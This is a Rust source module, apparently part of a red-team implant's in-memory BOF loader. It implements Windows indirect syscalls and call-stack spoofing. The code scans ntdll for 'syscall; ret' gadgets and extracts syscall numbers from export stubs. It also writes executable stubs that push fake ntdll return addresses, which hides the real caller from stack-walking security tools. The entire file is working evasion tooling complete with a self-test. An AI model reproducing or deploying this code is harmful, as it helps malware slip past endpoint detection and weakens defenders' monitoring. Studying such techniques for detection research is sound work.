//! Optional Windows indirect syscall support for in-process loader memory
//! operations (COFF BOF / BOF-PE allocation, protection and release).
//!
//! Disabled by default (`indirect_syscall: false`). When enabled on
//! Windows/amd64, `alloc_rw`/`protect_mem`/`free_mem` call small stubs in a
//! private RX page that load the SSN into EAX (extracted from ntdll's export
//! stubs) and jump to a `syscall; ret` gadget inside ntdll, avoiding the
//! kernel32 Virtual* API entry points. Other Windows architectures always use
//! the normal APIs.
//!
//! With `call_stack_spoof: true` (also Windows/amd64 + indirect syscall), the
//! stubs additionally push two ntdll `ret` return addresses onto the stack
//! before the syscall (copying stack arguments into the shifted slots), so a
//! user-mode stack walk observed during the syscall sees ntdll leaf frames
//! instead of the direct caller, then unwinds back to the real return address.

use std::ffi::c_void;
use std::sync::atomic::{AtomicBool, Ordering};

static ENABLED: AtomicBool = AtomicBool::new(false);
static STACK_SPOOF: AtomicBool = AtomicBool::new(false);

#[link(name = "kernel32")]
extern "system" {
    fn VirtualAlloc(addr: *mut c_void, size: usize, alloc_type: u32, protect: u32) -> *mut c_void;
    fn VirtualFree(addr: *mut c_void, size: usize, free_type: u32) -> i32;
    fn VirtualProtect(addr: *mut c_void, size: usize, new_protect: u32, old: *mut u32) -> i32;
}

const MEM_COMMIT_RESERVE: u32 = 0x3000;
const MEM_RELEASE: u32 = 0x8000;
const PAGE_READWRITE: u32 = 0x04;

/// Enable/disable indirect syscall routing and optional return-address chain
/// spoofing. On unsupported platforms or if ntdll stub resolution fails this
/// leaves the native API path active.
pub(crate) fn configure(indirect: bool, stack_spoof: bool) {
    let active = if indirect {
        #[cfg(target_arch = "x86_64")]
        {
            indirect::prepare()
        }
        #[cfg(not(target_arch = "x86_64"))]
        {
            false
        }
    } else {
        false
    };
    ENABLED.store(active, Ordering::SeqCst);
    STACK_SPOOF.store(active && stack_spoof, Ordering::SeqCst);
}

pub(crate) fn enabled() -> bool {
    ENABLED.load(Ordering::SeqCst)
}

#[cfg(target_arch = "x86_64")]
pub(crate) fn stack_spoof_enabled() -> bool {
    STACK_SPOOF.load(Ordering::SeqCst)
}

pub(crate) fn alloc_rw(size: usize) -> *mut c_void {
    #[cfg(target_arch = "x86_64")]
    if enabled() {
        if let Some(table) = indirect::table() {
            let func = if STACK_SPOOF.load(Ordering::SeqCst) {
                table.alloc_spoof.unwrap_or(table.alloc)
            } else {
                table.alloc
            };
            let handle = usize::MAX as *mut c_void;
            let mut base: *mut c_void = std::ptr::null_mut();
            let mut region = size.max(1);
            let status = unsafe {
                (func)(handle, &mut base, 0, &mut region, MEM_COMMIT_RESERVE, PAGE_READWRITE)
            };
            if status >= 0 && !base.is_null() {
                return base;
            }
        }
    }
    unsafe { VirtualAlloc(std::ptr::null_mut(), size, MEM_COMMIT_RESERVE, PAGE_READWRITE) }
}

pub(crate) fn protect_mem(addr: *mut c_void, size: usize, new_protect: u32, old: *mut u32) -> i32 {
    #[cfg(target_arch = "x86_64")]
    if enabled() {
        if let Some(table) = indirect::table() {
            let func = if STACK_SPOOF.load(Ordering::SeqCst) {
                table.protect_spoof.unwrap_or(table.protect)
            } else {
                table.protect
            };
            let handle = usize::MAX as *mut c_void;
            let mut base = addr;
            let mut region = size;
            let mut old_protect: u32 = 0;
            let status = unsafe {
                (func)(handle, &mut base, &mut region, new_protect, &mut old_protect)
            };
            if status >= 0 {
                if !old.is_null() {
                    unsafe {
                        *old = old_protect;
                    }
                }
                return 1;
            }
            return 0;
        }
    }
    unsafe { VirtualProtect(addr, size, new_protect, old) }
}

pub(crate) fn free_mem(addr: *mut c_void) -> i32 {
    #[cfg(target_arch = "x86_64")]
    if enabled() {
        if let Some(table) = indirect::table() {
            let func = if STACK_SPOOF.load(Ordering::SeqCst) {
                table.free_spoof.unwrap_or(table.free)
            } else {
                table.free
            };
            let handle = usize::MAX as *mut c_void;
            let mut base = addr;
            let mut region: usize = 0;
            let status = unsafe { (func)(handle, &mut base, &mut region, MEM_RELEASE) };
            return if status >= 0 { 1 } else { 0 };
        }
    }
    unsafe { VirtualFree(addr, 0, MEM_RELEASE) }
}

/// Raw self-test for the indirect syscall table (Windows/amd64), covering both
/// plain and stack-spoofed stubs without changing the global routing flag.
#[cfg(target_arch = "x86_64")]
pub(crate) fn indirect_self_test() -> bool {
    indirect::self_test()
}

#[cfg(all(windows, target_arch = "x86_64"))]
mod indirect {
    use super::{MEM_COMMIT_RESERVE, MEM_RELEASE, PAGE_READWRITE};
    use std::ffi::c_void;
    use std::sync::OnceLock;

    type FnAlloc =
        unsafe extern "system" fn(*mut c_void, *mut *mut c_void, usize, *mut usize, u32, u32) -> i32;
    type FnProtect =
        unsafe extern "system" fn(*mut c_void, *mut *mut c_void, *mut usize, u32, *mut u32) -> i32;
    type FnFree = unsafe extern "system" fn(*mut c_void, *mut *mut c_void, *mut usize, u32) -> i32;

    #[derive(Clone, Copy)]
    pub(super) struct Table {
        pub(super) alloc: FnAlloc,
        pub(super) protect: FnProtect,
        pub(super) free: FnFree,
        pub(super) alloc_spoof: Option<FnAlloc>,
        pub(super) protect_spoof: Option<FnProtect>,
        pub(super) free_spoof: Option<FnFree>,
    }

    static TABLE: OnceLock<Option<Table>> = OnceLock::new();

    #[link(name = "kernel32")]
    extern "system" {
        fn GetModuleHandleA(name: *const u8) -> *mut c_void;
        fn GetProcAddress(module: *mut c_void, name: *const u8) -> *mut c_void;
        fn VirtualAlloc(addr: *mut c_void, size: usize, alloc_type: u32, protect: u32) -> *mut c_void;
        fn VirtualProtect(addr: *mut c_void, size: usize, new_protect: u32, old: *mut u32) -> i32;
        fn FlushInstructionCache(process: *mut c_void, base: *const c_void, size: usize) -> i32;
    }

    const PAGE_EXECUTE_READ: u32 = 0x20;
    const STUB_STRIDE: usize = 64;

    pub(crate) fn prepare() -> bool {
        table().is_some()
    }

    pub(crate) fn table() -> Option<&'static Table> {
        TABLE.get_or_init(build_table).as_ref()
    }

    unsafe fn read_u16(p: *const u8) -> u16 {
        u16::from_le_bytes([*p, *p.add(1)])
    }

    unsafe fn read_u32(p: *const u8) -> u32 {
        u32::from_le_bytes([*p, *p.add(1), *p.add(2), *p.add(3)])
    }

    /// Find up to two `syscall; ret` gadgets in ntdll executable sections.
    /// Returns (gadget_address, ret_site1, ret_site2) where ret sites point at
    /// the trailing `ret` byte inside each leaf syscall stub.
    fn find_gadgets(module: usize) -> Option<(usize, u64, u64)> {
        unsafe {
            let base = module as *const u8;
            if read_u16(base) != 0x5a4d {
                return None;
            }
            let pe = module.checked_add(read_u32(base.add(0x3c)) as usize)?;
            if read_u32(pe as *const u8) != 0x0000_4550 {
                return None;
            }
            let num_sections = read_u16((pe + 6) as *const u8) as usize;
            let opt_size = read_u16((pe + 20) as *const u8) as usize;
            let opt = pe + 24;
            let secs = opt + opt_size;
            let mut found: Vec<usize> = Vec::new();
            for i in 0..num_sections {
                let sh = secs + i * 40;
                let chars = read_u32((sh + 36) as *const u8);
                if chars & 0x2000_0000 == 0 {
                    continue;
                }
                let vsize = read_u32((sh + 8) as *const u8) as usize;
                let va = read_u32((sh + 12) as *const u8) as usize;
                let rsize = read_u32((sh + 16) as *const u8) as usize;
                let len = rsize.max(vsize);
                if len < 3 || va.checked_add(len).is_none() {
                    continue;
                }
                let bytes = std::slice::from_raw_parts((module + va) as *const u8, len);
                for off in 0..=len - 3 {
                    if bytes[off] == 0x0f && bytes[off + 1] == 0x05 && bytes[off + 2] == 0xc3 {
                        found.push(module + va + off);
                        if found.len() >= 2 {
                            break;
                        }
                    }
                }
                if found.len() >= 2 {
                    break;
                }
            }
            let gadget = *found.first()?;
            let ret1 = (gadget + 2) as u64;
            let ret2 = found.get(1).map(|g| (*g + 2) as u64).unwrap_or(ret1);
            Some((gadget, ret1, ret2))
        }
    }

    unsafe fn extract_ssn(addr: usize) -> Option<u16> {
        if addr == 0 {
            return None;
        }
        let bytes = std::slice::from_raw_parts(addr as *const u8, 32);
        if bytes.starts_with(&[0x4c, 0x8b, 0xd1, 0xb8]) {
            let ssn = u32::from_le_bytes([bytes[4], bytes[5], bytes[6], bytes[7]]);
            if ssn <= 0xffff {
                return Some(ssn as u16);
            }
        }
        // Fallback: locate `mov eax, imm32` before a nearby `syscall`.
        for i in 0..bytes.len().saturating_sub(5) {
            if bytes[i] != 0xb8 {
                continue;
            }
            let ssn = u32::from_le_bytes([bytes[i + 1], bytes[i + 2], bytes[i + 3], bytes[i + 4]]);
            let end = (i + 24).min(bytes.len());
            if ssn <= 0xffff && i + 5 < end && bytes[i + 5..end].windows(2).any(|w| w == [0x0f, 0x05]) {
                return Some(ssn as u16);
            }
        }
        None
    }

    fn build_plain_stub(ssn: u16, gadget: u64) -> Vec<u8> {
        let mut out = Vec::with_capacity(22);
        out.extend_from_slice(&[0x4c, 0x8b, 0xd1]); // mov r10, rcx
        out.push(0xb8); // mov eax, imm32
        out.extend_from_slice(&(ssn as u32).to_le_bytes());
        // jmp qword ptr [rip+0]; dq gadget
        out.extend_from_slice(&[0xff, 0x25, 0x00, 0x00, 0x00, 0x00]);
        out.extend_from_slice(&gadget.to_le_bytes());
        out
    }

    /// Build a stub that shifts stack arguments and pushes two ntdll `ret`
    /// addresses before the syscall. `stack_args` is 0..=2 (5th/6th args).
    fn build_spoof_stub(ssn: u16, gadget: u64, fake1: u64, fake2: u64, stack_args: u8) -> Vec<u8> {
        let mut out = Vec::with_capacity(STUB_STRIDE);
        out.extend_from_slice(&[0x4c, 0x8b, 0xd1]); // mov r10, rcx
        if stack_args >= 1 {
            // mov r11, [rsp+0x28]; mov [rsp+0x18], r11
            out.extend_from_slice(&[0x4c, 0x8b, 0x5c, 0x24, 0x28]);
            out.extend_from_slice(&[0x4c, 0x89, 0x5c, 0x24, 0x18]);
        }
        if stack_args >= 2 {
            // mov r11, [rsp+0x30]; mov [rsp+0x20], r11
            out.extend_from_slice(&[0x4c, 0x8b, 0x5c, 0x24, 0x30]);
            out.extend_from_slice(&[0x4c, 0x89, 0x5c, 0x24, 0x20]);
        }
        // push fake2; push fake1 (mov rax, imm64; push rax)
        out.extend_from_slice(&[0x48, 0xb8]);
        out.extend_from_slice(&fake2.to_le_bytes());
        out.push(0x50);
        out.extend_from_slice(&[0x48, 0xb8]);
        out.extend_from_slice(&fake1.to_le_bytes());
        out.push(0x50);
        out.push(0xb8);
        out.extend_from_slice(&(ssn as u32).to_le_bytes());
        out.extend_from_slice(&[0xff, 0x25, 0x00, 0x00, 0x00, 0x00]);
        out.extend_from_slice(&gadget.to_le_bytes());
        out
    }

    unsafe fn call_roundtrip(alloc: FnAlloc, protect: FnProtect, free: FnFree) -> bool {
        let handle = usize::MAX as *mut c_void;
        let mut base: *mut c_void = std::ptr::null_mut();
        let mut size: usize = 4096;
        let status = alloc(handle, &mut base, 0, &mut size, MEM_COMMIT_RESERVE, PAGE_READWRITE);
        if status < 0 || base.is_null() {
            return false;
        }
        std::ptr::write_bytes(base as *mut u8, 0x5a, 4096);
        let mut base2 = base;
        let mut size2: usize = 4096;
        let mut old = 0u32;
        let status = protect(handle, &mut base2, &mut size2, 0x02, &mut old);
        if status < 0 {
            let mut b = base;
            let mut s: usize = 0;
            free(handle, &mut b, &mut s, MEM_RELEASE);
            return false;
        }
        let mut base3 = base;
        let mut size3: usize = 4096;
        let status = protect(handle, &mut base3, &mut size3, PAGE_READWRITE, &mut old);
        let pattern_ok = status >= 0 && std::ptr::read_volatile(base as *const u8) == 0x5a;
        let mut base4 = base;
        let mut size4: usize = 0;
        let free_status = free(handle, &mut base4, &mut size4, MEM_RELEASE);
        pattern_ok && free_status >= 0
    }

    fn build_table() -> Option<Table> {
        unsafe {
            let ntdll = GetModuleHandleA(b"ntdll.dll\0".as_ptr());
            if ntdll.is_null() {
                return None;
            }
            let (gadget, fake1, fake2) = find_gadgets(ntdll as usize)?;
            let alloc_addr = GetProcAddress(ntdll, b"NtAllocateVirtualMemory\0".as_ptr()) as usize;
            let protect_addr = GetProcAddress(ntdll, b"NtProtectVirtualMemory\0".as_ptr()) as usize;
            let free_addr = GetProcAddress(ntdll, b"NtFreeVirtualMemory\0".as_ptr()) as usize;
            if alloc_addr == 0 || protect_addr == 0 || free_addr == 0 {
                return None;
            }
            let alloc_ssn = extract_ssn(alloc_addr)?;
            let protect_ssn = extract_ssn(protect_addr)?;
            let free_ssn = extract_ssn(free_addr)?;
            let page = VirtualAlloc(std::ptr::null_mut(), 4096, MEM_COMMIT_RESERVE, PAGE_READWRITE) as *mut u8;
            if page.is_null() {
                return None;
            }
            let stubs: [Vec<u8>; 6] = [
                build_plain_stub(alloc_ssn, gadget as u64),
                build_plain_stub(protect_ssn, gadget as u64),
                build_plain_stub(free_ssn, gadget as u64),
                build_spoof_stub(alloc_ssn, gadget as u64, fake1, fake2, 2),
                build_spoof_stub(protect_ssn, gadget as u64, fake1, fake2, 1),
                build_spoof_stub(free_ssn, gadget as u64, fake1, fake2, 0),
            ];
            for (idx, stub) in stubs.iter().enumerate() {
                if stub.len() > STUB_STRIDE {
                    return None;
                }
                std::ptr::write_bytes(page.add(idx * STUB_STRIDE), 0xcc, STUB_STRIDE);
                std::ptr::copy_nonoverlapping(stub.as_ptr(), page.add(idx * STUB_STRIDE), stub.len());
            }
            let mut old = 0u32;
            if VirtualProtect(page as *mut c_void, 4096, PAGE_EXECUTE_READ, &mut old) == 0 {
                return None;
            }
            FlushInstructionCache(usize::MAX as *mut c_void, page as *const c_void, 4096);
            let stub = |idx: usize| page.add(idx * STUB_STRIDE) as *const c_void;
            Some(Table {
                alloc: std::mem::transmute(stub(0)),
                protect: std::mem::transmute(stub(1)),
                free: std::mem::transmute(stub(2)),
                alloc_spoof: Some(std::mem::transmute(stub(3))),
                protect_spoof: Some(std::mem::transmute(stub(4))),
                free_spoof: Some(std::mem::transmute(stub(5))),
            })
        }
    }

    pub(crate) fn self_test() -> bool {
        let Some(table) = table() else {
            return false;
        };
        unsafe {
            if !call_roundtrip(table.alloc, table.protect, table.free) {
                return false;
            }
            if let (Some(a), Some(p), Some(f)) =
                (table.alloc_spoof, table.protect_spoof, table.free_spoof)
            {
                return call_roundtrip(a, p, f);
            }
            true
        }
    }
}
